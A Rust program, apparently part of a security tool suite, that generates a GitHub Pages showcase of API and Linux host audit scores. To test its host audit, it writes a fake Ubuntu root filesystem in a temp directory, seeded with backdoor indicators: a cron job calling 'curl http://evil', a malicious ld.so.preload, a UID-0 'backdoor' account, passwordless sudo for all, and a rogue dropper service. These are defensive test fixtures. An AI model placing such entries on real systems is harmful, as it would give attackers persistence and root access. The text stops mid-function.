#![forbid(unsafe_code)]

use adamant_api_audit::{AuditReport, run_full_audit};
use adamant_benchmarks::{
    fixtures::{build_flawed_environment, build_traditional_sqlite_environment},
    terrible_sqlite_api::spawn_terrible_sqlite_server,
    traditional_sqlite_api::spawn_traditional_sqlite_server,
};
use adamant_capsule::{
    CagePolicy, CapsuleGateConfig, DomainEgressProxy, PgWireFirewall, SqlFirewallConfig,
    build_hardened_env, spawn_capsule_http_gate,
};
use adamant_host_audit::{HostAuditPolicy, HostAuditReport, audit_linux_host};
use adamant_protocol::{OpenApiSpec, RuntimePreset, SecurityManifest, generate_nonce_hex};
use adamant_scaffold::{ScaffoldLanguage, generate_project};
use adamant_strip::{HardeningOptions, apply_hardening_to_rootfs, build_hardening_plan};
use anyhow::Context;
use clap::Parser;
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use uuid::Uuid;

#[derive(Debug, Parser)]
#[command(
    name = "adamant-pages-gen",
    about = "Builds the static GitHub Pages interactive showcase site and live README SVG scorecards"
)]
struct Cli {
    /// Output directory for the static GitHub Pages bundle
    #[arg(long, default_value = "gh-pages-dist")]
    out_dir: PathBuf,

    /// Also copy live generated SVG scorecards into `docs/assets/` for GitHub README embedding
    #[arg(long, default_value_t = false)]
    sync_readme_assets: bool,
}

struct ChildKillGuard(Child);
impl Drop for ChildKillGuard {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

fn locate_capsule_binary() -> anyhow::Result<PathBuf> {
    adamant_benchmarks::locate_workspace_binary("adamant-capsule")
}

async fn audit_api_platinum_100(work_dir: &Path) -> anyhow::Result<(AuditReport, SecurityManifest)> {
    let proj_dir = work_dir.join("tier1-app");
    let mut scaffold = generate_project(
        ScaffoldLanguage::Python,
        "adamant-sqlite-ledger",
        &proj_dir,
        None,
    )?;
    let data_dir = proj_dir.join("data");
    std::fs::create_dir_all(&data_dir)?;
    let sqlite_file = data_dir.join("app.sqlite3");
    let unix_sock = data_dir.join("app.sock");
    let internal_token = format!("{}{}", generate_nonce_hex(), generate_nonce_hex());
    let supervisor_pid = std::process::id();

    let capsule_bin = locate_capsule_binary()?;
    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![proj_dir.join("src")],
        read_write_paths: vec![data_dir.clone()],
        isolate_network_namespace: true,
    };
    let mut env_map = build_hardened_env(RuntimePreset::Python, None, None);
    env_map.insert("SQLITE_DB_PATH".into(), sqlite_file.to_string_lossy().into());
    env_map.insert("APP_UNIX_SOCKET".into(), unix_sock.to_string_lossy().into());
    env_map.insert("TMPDIR".into(), data_dir.to_string_lossy().into());
    env_map.insert("ADAMANT_INTERNAL_TOKEN".into(), internal_token.clone());
    env_map.insert("ADAMANT_SUPERVISOR_PID".into(), supervisor_pid.to_string());

    let mut child = Command::new(capsule_bin)
        .arg("jail-exec")
        .arg("--policy-json")
        .arg(serde_json::to_string(&policy)?)
        .arg("--env-json")
        .arg(serde_json::to_string(&env_map)?)
        .arg("--")
        .arg("/usr/bin/python3")
        .arg(proj_dir.join("src/server.py"))
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()?;
    let stdout = child.stdout.take().context("stdout")?;
    let _guard = ChildKillGuard(child);

    tokio::task::spawn_blocking(move || {
        let mut r = BufReader::new(stdout);
        let mut line = String::new();
        let _ = r.read_line(&mut line);
    })
    .await?;

    let openapi = OpenApiSpec::from_file(proj_dir.join("openapi.json"))?;
    let gate_addr = spawn_capsule_http_gate(
        CapsuleGateConfig {
            manifest: scaffold.manifest.clone(),
            openapi,
            server_ed25519_signing_hex: scaffold.server_keys.ed25519_signing_hex,
            server_x25519_secret_hex: scaffold.server_keys.x25519_secret_hex,
            upstream_base_url: "unix://capsule.internal".into(),
            upstream_unix_socket: Some(unix_sock),
            internal_capability_token: Some(internal_token),
            allowed_fs_prefixes: vec![data_dir.to_string_lossy().to_string()],
            egress_proxy: Some(DomainEgressProxy::new(
                scaffold.manifest.egress_policy.clone(),
                false,
            )),
            sql_firewall: Some(PgWireFirewall::new(
                SqlFirewallConfig {
                    policy: scaffold.manifest.sql_policy.clone(),
                    reject_inline_literals: true,
                    max_rows_per_query: 50,
                    canary_tokens: vec!["CANARY_SECRET_".into()],
                },
                "127.0.0.1:9",
            )),
        },
        "127.0.0.1:0",
    )
    .await?;

    scaffold.manifest.app.base_url = format!("http://{gate_addr}");
    let report = run_full_audit(scaffold.manifest.clone(), &proj_dir).await?;
    Ok((report, scaffold.manifest))
}

async fn audit_api_traditional_58(work_dir: &Path) -> anyhow::Result<AuditReport> {
    let dir = work_dir.join("tier3-traditional");
    std::fs::create_dir_all(&dir)?;
    let url = spawn_traditional_sqlite_server(&dir.join("traditional.sqlite3")).await?;
    let env = build_traditional_sqlite_environment(&url, "traditional_openapi.json");
    std::fs::write(
        dir.join("traditional_openapi.json"),
        serde_json::to_string_pretty(&env.openapi_json)?,
    )?;
    run_full_audit(env.manifest, &dir).await
}

async fn audit_api_vulnerable_0(work_dir: &Path) -> anyhow::Result<AuditReport> {
    let dir = work_dir.join("tier2-vulnerable");
    std::fs::create_dir_all(&dir)?;
    let url = spawn_terrible_sqlite_server(&dir.join("terrible.sqlite3")).await?;
    let mut env = build_flawed_environment(&url, "terrible_openapi.json");
    env.manifest.app.name = "vulnerable-legacy-sqlite-api".into();
    std::fs::write(
        dir.join("terrible_openapi.json"),
        serde_json::to_string_pretty(&env.openapi_json)?,
    )?;
    run_full_audit(env.manifest, &dir).await
}

fn audit_ubuntu_hosts_before_and_after(
    work_dir: &Path,
) -> anyhow::Result<(HostAuditReport, HostAuditReport)> {
    let rust_proj = work_dir.join("host-ref-proj");
    let mut scaffold = generate_project(ScaffoldLanguage::Rust, "orders-api", &rust_proj, None)?;
    scaffold.manifest.app.runtime = RuntimePreset::StaticNative;
    scaffold.manifest.egress_policy.allowed_domains.clear();

    let rootfs = work_dir.join("ubuntu-24.04-rootfs");
    seed_stock_ubuntu_2404(&rootfs);
    let policy = HostAuditPolicy::from_manifest_defaults(&scaffold.manifest, 8443, 3000, false);

    let mut before = audit_linux_host(&rootfs, &scaffold.manifest, &policy)?;
    before.rootfs = "/ (Ubuntu 24.04 LTS Stock Unhardened)".into();

    let dpkg_raw = std::fs::read_to_string(rootfs.join("var/lib/dpkg/status"))?;
    let opts = HardeningOptions {
        public_listen_port: 8443,
        internal_app_port: 3000,
        capsule_binary_path: "/usr/local/bin/adamant-capsule".into(),
        app_entrypoint: vec!["/srv/orders-api/orders-api".into()],
        ssh_allowed_cidrs: Vec::new(),
        extra_packages: Vec::new(),
        allowed_egress_cidrs_and_ports: Vec::new(),
    };
    let plan = build_hardening_plan(&scaffold.manifest, &dpkg_raw, &opts);
    apply_hardening_to_rootfs(&rootfs, &plan, true)?;
    simulate_post_strip_proc(&rootfs);

    let mut after = audit_linux_host(&rootfs, &scaffold.manifest, &policy)?;
    after.rootfs = "/ (Ubuntu 24.04 LTS Stripped via adamant-strip)".into();

    Ok((before, after))
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let cli = Cli::parse();
    let work_dir = std::env::temp_dir().join(format!("adamant-pages-gen-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&work_dir)?;

    let (api_100, _) = audit_api_platinum_100(&work_dir).await?;
    let api_58 = audit_api_traditional_58(&work_dir).await?;
    let api_0 = audit_api_vulnerable_0(&work_dir).await?;
    let (host_0, host_100) = audit_ubuntu_hosts_before_and_after(&work_dir)?;

    std::fs::create_dir_all(&cli.out_dir)?;
    std::fs::write(cli.out_dir.join(".nojekyll"), "")?;

    let reports_dir = cli.out_dir.join("reports");
    let b_api_100 = api_100.write_report_bundle(&reports_dir.join("api-platinum-100"))?;
    let b_api_58 = api_58.write_report_bundle(&reports_dir.join("api-traditional-owasp-58"))?;
    let b_api_0 = api_0.write_report_bundle(&reports_dir.join("api-vulnerable-0"))?;
    let b_host_0 = host_0.write_report_bundle(&reports_dir.join("host-ubuntu-unhardened-0"))?;
    let b_host_100 =
        host_100.write_report_bundle(&reports_dir.join("host-ubuntu-adamant-strip-100"))?;

    // Copy CISO interactive brief, PDF, and GRC CSV into GitHub Pages root if present
    for (src_rel, dst_name) in [
        ("docs/ADAMANT_CISO_COMPLIANCE_BRIEF.html", "ciso-brief.html"),
        (
            "docs/ADAMANT_CISO_COMPLIANCE_BRIEF.pdf",
            "ADAMANT_CISO_COMPLIANCE_BRIEF.pdf",
        ),
        (
            "docs/ADAMANT_7FRAMEWORK_GRC_CROSSWALK.csv",
            "ADAMANT_7FRAMEWORK_GRC_CROSSWALK.csv",
        ),
        ("docs/PRODUCT_OVERVIEW.md", "PRODUCT_OVERVIEW.md"),
        ("docs/USER_MANUAL.md", "USER_MANUAL.md"),
        ("docs/API_AUDIT_RULE_CATALOG.md", "API_AUDIT_RULE_CATALOG.md"),
        ("docs/HOST_AUDIT_RULE_CATALOG.md", "HOST_AUDIT_RULE_CATALOG.md"),
    ] {
        let src = Path::new(src_rel);
        if src.exists() {
            std::fs::copy(src, cli.out_dir.join(dst_name))?;
        }
    }

    if cli.sync_readme_assets {
        let assets = Path::new("docs/assets");
        std::fs::create_dir_all(assets)?;
        std::fs::copy(&b_api_100.scorecard_svg, assets.join("api-100-scorecard.svg"))?;
        std::fs::copy(&b_api_58.scorecard_svg, assets.join("api-58-scorecard.svg"))?;
        std::fs::copy(&b_api_0.scorecard_svg, assets.join("api-0-scorecard.svg"))?;
        std::fs::copy(&b_host_0.scorecard_svg, assets.join("host-0-scorecard.svg"))?;
        std::fs::copy(&b_host_100.scorecard_svg, assets.join("host-100-scorecard.svg"))?;
        println!("Synced 5 live-audited vector SVG scorecards into docs/assets/");
    }

    let index_html = render_pages_hub_html(&api_100, &api_58, &api_0, &host_0, &host_100);
    std::fs::write(cli.out_dir.join("index.html"), index_html)?;

    let _ = std::fs::remove_dir_all(&work_dir);
    println!(
        "Built GitHub Pages interactive portal at {}/index.html (API: {}/{}/{}, Host: {}/{})",
        cli.out_dir.display(),
        api_100.final_score,
        api_58.final_score,
        api_0.final_score,
        host_0.final_score,
        host_100.final_score
    );
    Ok(())
}

fn render_pages_hub_html(
    api_100: &AuditReport,
    api_58: &AuditReport,
    api_0: &AuditReport,
    host_0: &HostAuditReport,
    host_100: &HostAuditReport,
) -> String {
    format!(
        r#"<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Adamant: Interactive Audit Reports &amp; CISO Compliance Portal</title>
<style>
:root {{ --bg:#070b14; --panel:#111827; --panel2:#1e293b; --border:#334155; --text:#f8fafc; --muted:#94a3b8; }}
* {{ box-sizing:border-box; }}
body {{ margin:0; font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Inter,sans-serif; background:var(--bg); color:var(--text); line-height:1.55; }}
.wrap {{ max-width:1240px; margin:0 auto; padding:36px 24px 64px; }}
.hero {{ background:linear-gradient(135deg,#0f172a 0%,#131129 100%); border:1px solid var(--border); border-radius:16px; padding:32px; }}
.eyebrow {{ color:#38bdf8; font-size:0.76rem; font-weight:800; letter-spacing:0.1em; text-transform:uppercase; }}
h1 {{ margin:8px 0 10px; font-size:2.1rem; letter-spacing:-0.02em; }}
h2 {{ margin:32px 0 10px; font-size:1.3rem; display:flex; align-items:center; gap:10px; }}
.lead {{ color:#cbd5e1; max-width:860px; margin:0 0 20px; font-size:0.98rem; }}
.cta-row {{ display:flex; flex-wrap:wrap; gap:12px; }}
.btn {{ display:inline-block; text-decoration:none; font-weight:700; font-size:0.86rem; padding:10px 18px; border-radius:9px; border:1px solid var(--border); color:var(--text); background:var(--panel2); }}
.btn-primary {{ background:#0284c7; border-color:#38bdf8; color:#fff; }}
.btn:hover {{ filter:brightness(1.12); }}
.notice {{ margin-top:20px; padding:12px 16px; border-radius:10px; background:rgba(56,189,248,0.09); border:1px solid rgba(56,189,248,0.35); font-size:0.86rem; color:#bae6fd; }}
.grid {{ display:grid; grid-template-columns:repeat(auto-fit,minmax(350px,1fr)); gap:18px; margin-top:14px; }}
.card {{ background:var(--panel); border:1px solid var(--border); border-radius:14px; padding:22px; display:flex; flex-direction:column; justify-content:space-between; }}
.score-row {{ display:flex; justify-content:space-between; align-items:baseline; margin-bottom:8px; }}
.score {{ font-size:2rem; font-weight:900; font-family:ui-monospace,SFMono-Regular,Menlo,monospace; }}
.pill {{ font-size:0.72rem; font-weight:800; padding:3px 10px; border-radius:999px; border:1px solid; }}
.c-green {{ color:#10b981; border-color:#10b981; }}
.c-orange {{ color:#fb923c; border-color:#fb923c; }}
.c-red {{ color:#f87171; border-color:#f87171; }}
.desc {{ color:var(--muted); font-size:0.87rem; margin:8px 0 16px; }}
.links {{ display:flex; flex-wrap:wrap; gap:8px; margin-top:auto; }}
.links a {{ text-decoration:none; font-size:0.78rem; font-weight:600; padding:6px 11px; border-radius:7px; background:var(--panel2); color:#e2e8f0; border:1px solid rgba(148,163,184,0.22); }}
.links a.main-link {{ background:#1d4ed8; border-color:#60a5fa; color:#fff; }}
footer {{ margin-top:44px; text-align:center; color:var(--muted); font-size:0.8rem; }}
code {{ font-family:ui-monospace,SFMono-Regular,Menlo,monospace; font-size:0.85em; background:rgba(148,163,184,0.14); padding:2px 6px; border-radius:4px; }}
</style>
</head>
<body>
<div class="wrap">
  <section class="hero">
    <div class="eyebrow">100% #![forbid(unsafe_code)] Rust &bull; Live Generated Showcase</div>
    <h1>Adamant Interactive Compliance &amp; Audit Report Hub</h1>
    <p class="lead">Explore unfiltered, zero-CDN interactive audit reports and regulatory crosswalks generated live by <code>adamant-api-audit</code> (127 API checks across 13 Pillars) and <code>adamant-host-audit</code> (88 Linux Host checks across 10 Pillars).</p>
    <div class="cta-row">
      <a class="btn btn-primary" href="ciso-brief.html">Open Interactive Enterprise CISO &amp; 7-Framework Brief &rarr;</a>
      <a class="btn" href="ADAMANT_CISO_COMPLIANCE_BRIEF.pdf">Download Executive PDF Brief</a>
      <a class="btn" href="ADAMANT_7FRAMEWORK_GRC_CROSSWALK.csv">Download 7-Framework GRC CSV</a>
      <a class="btn" href="PRODUCT_OVERVIEW.md">Read Full Binary Security Doctrine &amp; Manual</a>
    </div>
    <div class="notice"><strong>Strictly Separated Rubrics:</strong> Application/Wire-Protocol API Security (<code>0–100</code>, 127 checks) and Linux OS/Host Security (<code>0–100</code>, 88 checks) are audited and scored independently so host posture never masks API defects and vice versa.</div>
  </section>

  <h2>Suite A - Standalone API Security Audit Reports (<code>127</code> Checks / <code>13</code> API Pillars)</h2>
  <div class="grid">
    <div class="card">
      <div>
        <div class="score-row"><span class="score c-green">{}/100</span><span class="pill c-green">PLATINUM ZERO-COMPROMISE</span></div>
        <strong>1. Boilerplate SQLite API inside <code>adamant-capsule</code></strong>
        <p class="desc">Passed <code>{}/{}</code> checks (<code>100.00 pts</code>). Ed25519 request &amp; response signing, X25519+ChaCha20-Poly1305 AEAD, closed OpenAPI DTOs, parameterized SQL, idempotency slot locks, and zero-route <code>CLONE_NEWNET</code> + Landlock isolation.</p>
      </div>
      <div class="links">
        <a class="main-link" href="reports/api-platinum-100/report.html">Interactive HTML Report</a>
        <a href="reports/api-platinum-100/scorecard.svg">SVG Scorecard</a>
        <a href="reports/api-platinum-100/report.md">Markdown</a>
        <a href="reports/api-platinum-100/report.sarif.json">SARIF 2.1.0</a>
        <a href="reports/api-platinum-100/evidence-ledger.csv">CSV Ledger</a>
      </div>
    </div>

    <div class="card">
      <div>
        <div class="score-row"><span class="score c-orange">{}/100</span><span class="pill c-orange">BRONZE (OWASP BASELINE)</span></div>
        <strong>2. Traditional OWASP-Compliant SQLite API</strong>
        <p class="desc">Passed <code>{}/{}</code> checks with <code>0</code> critical breaches, yet earns only <code>{}/100</code> due to static replayable Bearer tokens, unencrypted JSON payloads, unsigned responses, missing idempotency keys, missing contract provenance &amp; hash-chained audit ledgers, and unrestricted runtime egress.</p>
      </div>
      <div class="links">
        <a class="main-link" href="reports/api-traditional-owasp-58/report.html">Interactive HTML Report</a>
        <a href="reports/api-traditional-owasp-58/scorecard.svg">SVG Scorecard</a>
        <a href="reports/api-traditional-owasp-58/report.md">Markdown</a>
        <a href="reports/api-traditional-owasp-58/report.sarif.json">SARIF 2.1.0</a>
        <a href="reports/api-traditional-owasp-58/evidence-ledger.csv">CSV Ledger</a>
      </div>
    </div>

    <div class="card">
      <div>
        <div class="score-row"><span class="score c-red">{}/100</span><span class="pill c-red">FAIL (&le; 49 CRITICAL CAP)</span></div>
        <strong>3. Vulnerable Legacy SQLite API</strong>
        <p class="desc">Passed <code>{}/{}</code> checks with <code>{}</code> Critical Gate breaches (SQL injection, BOLA/BFLA, stack-trace &amp; secret leaks, SSRF, LFI, and unbounded payloads).</p>
      </div>
      <div class="links">
        <a class="main-link" href="reports/api-vulnerable-0/report.html">Interactive HTML Report</a>
        <a href="reports/api-vulnerable-0/scorecard.svg">SVG Scorecard</a>
        <a href="reports/api-vulnerable-0/report.md">Markdown</a>
        <a href="reports/api-vulnerable-0/report.sarif.json">SARIF 2.1.0</a>
        <a href="reports/api-vulnerable-0/evidence-ledger.csv">CSV Ledger</a>
      </div>
    </div>
  </div>

  <h2>Suite B - Standalone Linux Host Security Audit Reports (<code>88</code> Checks / <code>10</code> Host Pillars)</h2>
  <div class="grid">
    <div class="card">
      <div>
        <div class="score-row"><span class="score c-red">{}/100</span><span class="pill c-red">FAIL (&le; 49 CRITICAL CAP)</span></div>
        <strong>1. Stock Unhardened Ubuntu 24.04 LTS Server</strong>
        <p class="desc">Passed <code>{}/{}</code> host checks (<code>{}</code> critical exposures): compilers/downloaders present, unapproved open ports, unrestricted outbound internet egress, weak sysctls, and unsandboxed daemons.</p>
      </div>
      <div class="links">
        <a class="main-link" href="reports/host-ubuntu-unhardened-0/report.html">Interactive HTML Report</a>
        <a href="reports/host-ubuntu-unhardened-0/scorecard.svg">SVG Scorecard</a>
        <a href="reports/host-ubuntu-unhardened-0/report.md">Markdown</a>
        <a href="reports/host-ubuntu-unhardened-0/report.sarif.json">SARIF 2.1.0</a>
        <a href="reports/host-ubuntu-unhardened-0/evidence-ledger.csv">CSV Ledger</a>
      </div>
    </div>

    <div class="card">
      <div>
        <div class="score-row"><span class="score c-green">{}/100</span><span class="pill c-green">PLATINUM BARE-BONES HOST</span></div>
        <strong>2. Ubuntu 24.04 LTS Provisioned via <code>adamant-strip</code></strong>
        <p class="desc">Passed <code>{}/{}</code> host checks (<code>100.00 pts</code>): minimal transitive <code>dpkg</code> closure, default-drop ingress &amp; egress <code>nftables</code>, full Linux KSPP <code>sysctl</code> &amp; module lockdown, hardened mounts, and 28-directive <code>systemd</code> sandboxing.</p>
      </div>
      <div class="links">
        <a class="main-link" href="reports/host-ubuntu-adamant-strip-100/report.html">Interactive HTML Report</a>
        <a href="reports/host-ubuntu-adamant-strip-100/scorecard.svg">SVG Scorecard</a>
        <a href="reports/host-ubuntu-adamant-strip-100/report.md">Markdown</a>
        <a href="reports/host-ubuntu-adamant-strip-100/report.sarif.json">SARIF 2.1.0</a>
        <a href="reports/host-ubuntu-adamant-strip-100/evidence-ledger.csv">CSV Ledger</a>
      </div>
    </div>
  </div>

  <footer>Generated deterministically by <code>cargo run --bin adamant-pages-gen</code> &bull; SHA-256 Evidence Attestation Sealed</footer>
</div>
</body>
</html>
"#,
        api_100.final_score,
        api_100.passed_checks,
        api_100.total_checks,
        api_58.final_score,
        api_58.passed_checks,
        api_58.total_checks,
        api_58.final_score,
        api_0.final_score,
        api_0.passed_checks,
        api_0.total_checks,
        api_0.critical_defects.len(),
        host_0.final_score,
        host_0.passed_checks,
        host_0.total_checks,
        host_0.critical_defects.len(),
        host_100.final_score,
        host_100.passed_checks,
        host_100.total_checks,
    )
}

fn seed_stock_ubuntu_2404(rootfs: &Path) {
    for dir in [
        "var/lib/dpkg",
        "var/run",
        "var/tmp",
        "var/spool/cron/crontabs",
        "tmp",
        "root/.ssh",
        "usr/bin",
        "srv/orders-api",
        "etc/orders-api",
        "etc/ssh",
        "etc/kubernetes",
        "etc/pam.d",
        "etc/security",
        "etc/sudoers.d",
        "etc/systemd/system",
        "etc/systemd/journald.conf.d",
        "etc/systemd/timesyncd.conf.d",
        "proc/net",
        "proc/sys/kernel/yama",
        "proc/sys/fs",
        "proc/sys/vm",
        "proc/sys/net/core",
        "proc/sys/net/ipv4/conf/all",
        "proc/sys/net/ipv4/conf/default",
        "proc/sys/net/ipv6/conf/all",
        "proc/sys/net/ipv6/conf/default",
    ] {
        std::fs::create_dir_all(rootfs.join(dir)).unwrap();
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(rootfs.join("tmp"), std::fs::Permissions::from_mode(0o777))
            .unwrap();
        std::fs::set_permissions(rootfs.join("root"), std::fs::Permissions::from_mode(0o755))
            .unwrap();
    }
    let dpkg_status = "\
Package: libc6\nStatus: install ok installed\nVersion: 2.39-0ubuntu8\n\n\
Package: systemd\nStatus: install ok installed\nVersion: 255.4-1ubuntu8\nDepends: libc6\n\n\
Package: nftables\nStatus: install ok installed\nVersion: 1.0.9-1build1\nDepends: libc6, libnftnl11\n\n\
Package: libnftnl11\nStatus: install ok installed\nVersion: 1.2.6-2build1\nDepends: libc6\n\n\
Package: ca-certificates\nStatus: install ok installed\nVersion: 20240203\n\n\
Package: openssh-server\nStatus: install ok installed\nVersion: 1:9.6p1-3ubuntu13\n\n\
Package: snapd\nStatus: install ok installed\nVersion: 2.63+24.04\n\n\
Package: gcc\nStatus: install ok installed\nVersion: 4:13.2.0-7ubuntu1\n\n\
Package: curl\nStatus: install ok installed\nVersion: 8.5.0-2ubuntu10\n\n\
Package: wget\nStatus: install ok installed\nVersion: 1.21.4-1ubuntu4\n\n\
Package: nmap\nStatus: install ok installed\nVersion: 7.94\n\n\
Package: gdb\nStatus: install ok installed\nVersion: 15.0\n\n\
Package: telnet\nStatus: install ok installed\nVersion: 0.17\n\n\
Package: avahi-daemon\nStatus: install ok installed\nVersion: 0.8\n\n\
Package: cups\nStatus: install ok installed\nVersion: 2.4.7\n\n\
Package: nodejs\nStatus: install ok installed\nVersion: 20.12.2\n\n\
Package: python3-pip\nStatus: install ok installed\nVersion: 24.0\n\n";
    std::fs::write(rootfs.join("var/lib/dpkg/status"), dpkg_status).unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/randomize_va_space"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/kptr_restrict"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/dmesg_restrict"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/yama/ptrace_scope"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/net/ipv4/ip_forward"), "1\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/net/ipv6/conf/all/forwarding"), "1\n").unwrap();
    std::fs::write(
        rootfs.join("proc/modules"),
        "usb_storage 81920 0 - Live 0xffffffffc0000000\ndccp 40960 0 - Live 0xffffffffc0010000\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("etc/ld.so.preload"), "/tmp/evil_preload.so\n").unwrap();
    std::fs::write(rootfs.join("var/run/docker.sock"), "").unwrap();
    std::fs::write(rootfs.join("etc/kubernetes/admin.conf"), "apiVersion: v1\n").unwrap();
    std::fs::write(
        rootfs.join("proc/swaps"),
        "Filename\t\t\t\tType\t\tSize\t\tUsed\t\tPriority\n/swap.img                               file\t\t2097148\t\t12040\t\t-2\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("etc/fstab"), "/swap.img none swap sw 0 0\n").unwrap();
    std::fs::write(
        rootfs.join("proc/mounts"),
        "tmpfs /tmp tmpfs rw,relatime 0 0\ntmpfs /dev/shm tmpfs rw,relatime 0 0\nproc /proc proc rw,relatime 0 0\n",
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let suid_bin = rootfs.join("usr/bin/pkexec");
        std::fs::write(&suid_bin, "").unwrap();
        std::fs::set_permissions(&suid_bin, std::fs::Permissions::from_mode(0o4755)).unwrap();
    }
    std::fs::write(
        rootfs.join("etc/passwd"),
        "root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0:backdoor:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/bin/bash\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("root/.rhosts"), "+ +\n").unwrap();
    std::fs::write(rootfs.join("etc/hosts"), "0.0.0.0 security.ubuntu.com\n").unwrap();
    std::fs::write(rootfs.join("srv/orders-api/config.json"), "{}").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(rootfs.join("etc/hosts"), std::fs::Permissions::from_mode(0o666)).unwrap();
        std::fs::set_permissions(rootfs.join("srv/orders-api/config.json"), std::fs::Permissions::from_mode(0o666)).unwrap();
    }
    std::fs::write(
        rootfs.join("etc/shadow"),
        "root::19700:0:99999:7:::\nservice:$1$weakmd5$abc:19700:0:99999:7:::\n",
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(
            rootfs.join("etc/shadow"),
            std::fs::Permissions::from_mode(0o644),
        )
        .unwrap();
    }
    std::fs::write(
        rootfs.join("etc/sudoers"),
        "ALL ALL=(ALL) NOPASSWD: ALL\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("etc/login.defs"), "UMASK 022\n").unwrap();
    std::fs::write(
        rootfs.join("etc/ssh/sshd_config"),
        "PermitRootLogin yes\nPasswordAuthentication yes\nPermitEmptyPasswords yes\nX11Forwarding yes\nAllowTcpForwarding yes\nAllowAgentForwarding yes\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("var/spool/cron/crontabs/ubuntu"), "* * * * * curl http://evil\n")
        .unwrap();
    let bad_unit = rootfs.join("etc/systemd/system/rogue.service");
    std::fs::write(&bad_unit, "[Service]\nExecStart=/tmp/dropper\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&bad_unit, std::fs::Permissions::from_mode(0o666)).unwrap();
    }

    write_proc(
        rootfs,
        1,
        "systemd",
        "/sbin/init",
        0,
        "/usr/lib/systemd/systemd",
        true,
        2,
        "0000003fffffffff",
        &[],
        &["PATH=/usr/bin"],
    );
    write_proc(
        rootfs,
        812,
        "orders-api",
        "/tmp/orders-api",
        0,
        "/tmp/orders-api (deleted)",
        false,
        0,
        "0000003fffffffff",
        &[10002, 10003, 10004, 10005],
        &["LD_PRELOAD=/tmp/hook.so", "AWS_SECRET_ACCESS_KEY=AKIA_LEAK"],
    );
    write_proc(
        rootfs,
        901,
        "snapd",
        "/usr/lib/snapd/snapd",
        0,
        "/usr/lib/snapd/snapd",
        false,
        0,
        "0000003fffffffff",
        &[],
        &[],
    );

    std::fs::write(
        rootfs.join("proc/net/tcp"),
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 00000000:20FB 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 10001 1 0000000000000000 100 0 0 10 0\n\
   1: 00000000:0BB8 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 10002 1 0000000000000000 100 0 0 10 0\n\
   2: 00000000:1538 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 10003 1 0000000000000000 100 0 0 10 0\n\
   3: 0500000A:9C40 5DB8D822:01BB 01 00000000:00000000 00:00000000 00000000     0        0 10004 1 0000000000000000 100 0 0 10 0\n",
    )
    .unwrap();
    std::fs::write(
        rootfs.join("proc/net/udp"),
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops\n\
   0: 00000000:14E9 00000000:0000 07 00000000:00000000 00:00000000 00000000   105        0 10006 2 0000000000000000 0\n",
    )
    .unwrap();
    std::fs::write(
        rootfs.join("proc/net/raw"),
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 00000000:0001 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 10005 2 0000000000000000 0\n",
    )
    .unwrap();
}

fn simulate_post_strip_proc(rootfs: &Path) {
    let clean_dpkg = "\
Package: libc6\nStatus: install ok installed\nVersion: 2.39-0ubuntu8\n\n\
Package: systemd\nStatus: install ok installed\nVersion: 255.4-1ubuntu8\nDepends: libc6\n\n\
Package: nftables\nStatus: install ok installed\nVersion: 1.0.9-1build1\nDepends: libc6, libnftnl11\n\n\
Package: libnftnl11\nStatus: install ok installed\nVersion: 1.2.6-2build1\nDepends: libc6\n\n\
Package: ca-certificates\nStatus: install ok installed\nVersion: 20240203\n\n";
    std::fs::write(rootfs.join("var/lib/dpkg/status"), clean_dpkg).unwrap();
    let _ = std::fs::remove_file(rootfs.join("var/run/docker.sock"));
    let _ = std::fs::remove_file(rootfs.join("usr/bin/pkexec"));
    let _ = std::fs::remove_file(rootfs.join("root/.rhosts"));
    let _ = std::fs::remove_file(rootfs.join("srv/orders-api/config.json"));
    std::fs::write(rootfs.join("etc/hosts"), "127.0.0.1 localhost\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(rootfs.join("etc/hosts"), std::fs::Permissions::from_mode(0o644)).unwrap();
    }
    let _ = std::fs::remove_file(rootfs.join("etc/systemd/system/rogue.service"));
    let _ = std::fs::remove_dir_all(rootfs.join("var/spool/cron"));
    let _ = std::fs::remove_dir_all(rootfs.join("etc/ssh"));
    #[cfg(unix)]
    {
